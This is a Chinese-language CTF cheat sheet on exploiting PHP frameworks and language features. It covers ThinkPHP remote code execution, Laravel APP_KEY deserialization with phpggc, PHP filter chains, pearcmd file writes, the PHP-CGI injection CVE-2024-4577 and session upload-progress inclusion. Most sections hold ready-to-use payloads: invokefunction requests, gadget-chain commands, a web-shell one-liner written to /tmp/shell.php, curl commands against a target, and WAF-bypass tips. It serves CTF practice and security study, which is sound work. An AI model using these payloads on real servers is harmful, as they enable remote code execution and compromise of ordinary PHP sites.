---
title: CTF Web - PHP 框架与语言特性利用
categories:
  - web
topics:
  - ThinkPHP
  - Laravel
  - PHP filter chain
  - pearcmd
  - PHP-CGI
  - 反序列化
signals:
  - ThinkPHP
  - Laravel
  - APP_KEY
  - pearcmd.php
  - php://filter
load_when: 题目是 PHP 框架/CMS，或已有 LFI 需要升级为 RCE，或需要框架反序列化链。
---

# CTF Web - PHP 框架与语言特性利用

> **适用版本**: ThinkPHP 5.x – 8.x、Laravel 8–11、PHP 7.x – 8.4、php-fpm
> **最后更新**: 2026-11-29
> **覆盖**: ThinkPHP RCE/反序列化、Laravel APP_KEY 与 gadget、PHP filter chain、pearcmd、PHP-CGI 参数注入、session 文件
> **参考**: ThinkPHP8 反序列化分析、Quarkslab Laravel gadget、PHP filter chain generator

## Table of Contents

- [识别与 Triage](#识别与-triage)
- [核心知识点](#核心知识点)
- [攻击链与解题流程](#攻击链与解题流程)
- [常见变体与绕过](#常见变体与绕过)
- [工具与脚本模板](#工具与脚本模板)
- [易错点与验证](#易错点与验证)
- [进阶方向](#进阶方向)
- [参考来源](#参考来源)

## 识别与 Triage

### 第一信号

- 报错页/图标/`X-Powered-By` 暴露 ThinkPHP、Laravel。
- 路由形如 `/index.php?s=...`、`/index.php/admin/...`。
- 有 LFI/文件包含，但无法直接写文件。
- 有 `APP_KEY`、`APP_DEBUG`、`.env` 泄露。

### 5 分钟检查清单

```bash
curl -s http://target/ | grep -iE "thinkphp|laravel|symfony"
curl -s http://target/index.php?s=index/index
curl -s http://target/.env
curl -s http://target/index.php?+config-create+...
```

### 现象与推断

| 现象 | 推断 |
| --- | --- |
| `ThinkPHP` 版本号 | 查对应 RCE/反序列化 |
| `.env` 可读 | APP_KEY 泄露 → Laravel 反序列化 |
| LFI 可包含 | filter chain / pearcmd / 日志 |
| PHP-CGI | CVE-2024-4577（Windows） |
| 上传进度 | session.upload_progress 写 session |

## 核心知识点

### 1. ThinkPHP

历史 RCE：

- 5.0.23/5.1.31：`s` 参数路由 + 方法调用链。
- 5.1.x：`index.php?s=index/\think\Request/input&filter[]=system&data=id`。
- 6.0.x：多语言/文件包含链。
- 8.0：反序列化 POP 链（需找 `__destruct`/`__call` 链）。

检测：

```bash
curl -s "http://target/index.php?s=index/\think\app/invokefunction&function=call_user_func_array&vars[0]=phpinfo&vars[1][]=1"
```

反序列化：入口常是 `unserialize(base64_decode(cookie))` 或缓存/队列；用 `phpggc` 生成链，注意命名空间与版本。

### 2. Laravel

- `APP_KEY` 泄露 → 解密 Cookie/加密数据；`phpggc Laravel/RCE*` 生成链。
- 反序列化点：`decrypt()`、Queue、`unserialize()`、签名 Cookie。
- Debug 模式（`APP_DEBUG=true`）配合 Ignition（CVE-2021-3129）可 RCE：`phpggc` + `facade/ignition`。
- `.env` 泄露是核心入口。

```bash
phpggc Laravel/RCE9 system id
```

### 3. PHP filter chain（LFI → RCE）

无需写文件，用 `php://filter` 的过滤器链构造任意内容：

```bash
python3 php_filter_chain_generator.py --chain '<?php system($_GET[0]); ?>'
# 输出 php://filter/convert.iconv..../resource=php://temp
```

把生成的长链作为 `file`/`page` 参数包含，即可执行。要求：

- 目标允许 `php://filter`（默认允许）。
- 有可控的 `include`/`require`/`file_get_contents` 并执行。

### 4. pearcmd.php

PHP 官方镜像/部分发行版带 `/usr/local/lib/php/pearcmd.php`。LFI 包含它并传参：

```text
?file=/usr/local/lib/php/pearcmd.php&+config-create+/<?=system($_GET[0]);?>+/tmp/shell.php
```

再包含 `/tmp/shell.php`。需要 `register_argc_argv=On`（CLI 默认，FPM 常 Off）。

### 5. PHP-CGI 参数注入

CVE-2024-4577（Windows，PHP-CGI，Best-Fit 字符映射）：

```text
?%ADd+allow_url_include%3d1+%ADd+auto_prepend_file%3dphp://input
```

配合 `POST: <?php system('whoami'); ?>`。影响 PHP 8.1–8.3（Windows，特定代码页）。

### 6. session.upload_progress

无写权限时：

1. 上传文件，`PHP_SESSION_UPLOAD_PROGRESS` 写入 session 文件。
2. session 内容含文件名（可控）。
3. LFI 包含 `/tmp/sess_<PHPSESSID>`。

```bash
curl -F "PHP_SESSION_UPLOAD_PROGRESS=<?php system('id');?>" -F "f=@a.txt" \
  -b "PHPSESSID=abc" http://target/upload
```

### 7. 其他语言特性

- `preg_replace /e`（PHP < 7）。
- `assert()` 字符串执行（旧版）。
- `create_function`。
- `include` 的 `data://`、`php://input`（需 `allow_url_include=On`）。
- 反序列化中的 `__wakeup` 绕过（`C` 格式、属性数）。

## 攻击链与解题流程

### Step 1：指纹

版本、框架、`.env`、debug 页、路由风格。

### Step 2：找入口

- 已知 CVE 直接打。
- 反序列化点（Cookie/参数/缓存）。
- LFI 包含点。

### Step 3：升级为 RCE

- ThinkPHP：方法调用/反序列化。
- Laravel：APP_KEY + phpggc。
- LFI：filter chain / pearcmd / session / 日志。

### Step 4：验证

```bash
curl "http://target/?file=php://filter/.../resource=php://temp&0=id"
```

## 常见变体与绕过

- **禁用 `allow_url_include`**：用 filter chain/pearcmd。
- **`open_basedir`**：找可写目录/临时文件。
- **WAF 拦 `php://`**：编码/大小写/双重 URL 编码。
- **ThinkPHP 版本不明**：用多版本 payload 扫。
- **Laravel APP_KEY 泄漏但无链**：用 `phpggc` 对应版本。
- **Session 路径未知**：`session.save_path` 泄露/默认 `/tmp`。

## 工具与脚本模板

### phpggc

```bash
phpggc -l | grep -i laravel
phpggc Laravel/RCE9 system 'id' -b
```

### filter chain 生成

```bash
git clone https://github.com/synacktiv/php_filter_chain_generator
python3 php_filter_chain_generator.py --chain '<?php system($_GET[0]); ?>'
```

### ThinkPHP 检测

```bash
curl -s "http://target/index.php?s=index/\think\app/invokefunction&function=phpinfo&vars[0]=1"
```

## 易错点与验证

| 易错点 | 现象 | 修正 |
| --- | --- | --- |
| 版本不对 | payload 无效 | 指纹精确到小版本 |
| 反序列化编码错 | 解析失败 | base64/urlencode 对齐 |
| `register_argc_argv` Off | pearcmd 无效 | 换 filter chain |
| filter chain 太长 | 请求头/URL 超限 | 分段/改 POST |
| session 未落盘 | 包含为空 | 触发 `session_start` |
| 大小写/命名空间 | 类找不到 | 按框架版本调整 |

## 进阶方向

- PHP 8.4 新特性与绕过。
- Composer 依赖链审计。
- FPM 权限与 `pool` 配置利用。
- 框架缓存/队列反序列化。

## 参考来源

- [ThinkPHP 8.0 反序列化分析](https://www.ctfiot.com/209331.html) — 访问于 2026-11-29
- [Quarkslab - Laravel gadget chain](https://blog.quarkslab.com/php-deserialization-attacks-and-a-new-gadget-chain-in-laravel.html) — 访问于 2026-11-29
- [php_filter_chain_generator](https://github.com/synacktiv/php_filter_chain_generator) — 访问于 2026-11-29
- [phpggc](https://github.com/ambionics/phpggc) — 访问于 2026-11-29
- [PHP-CGI CVE-2024-4577（Wiz 分析）](https://www.wiz.io/blog/critical-rce-php-cgi-vulnerability) — 访问于 2026-11-29
- [PHP 手册 - 过滤器](https://www.php.net/manual/en/filters.php) — 访问于 2026-11-29
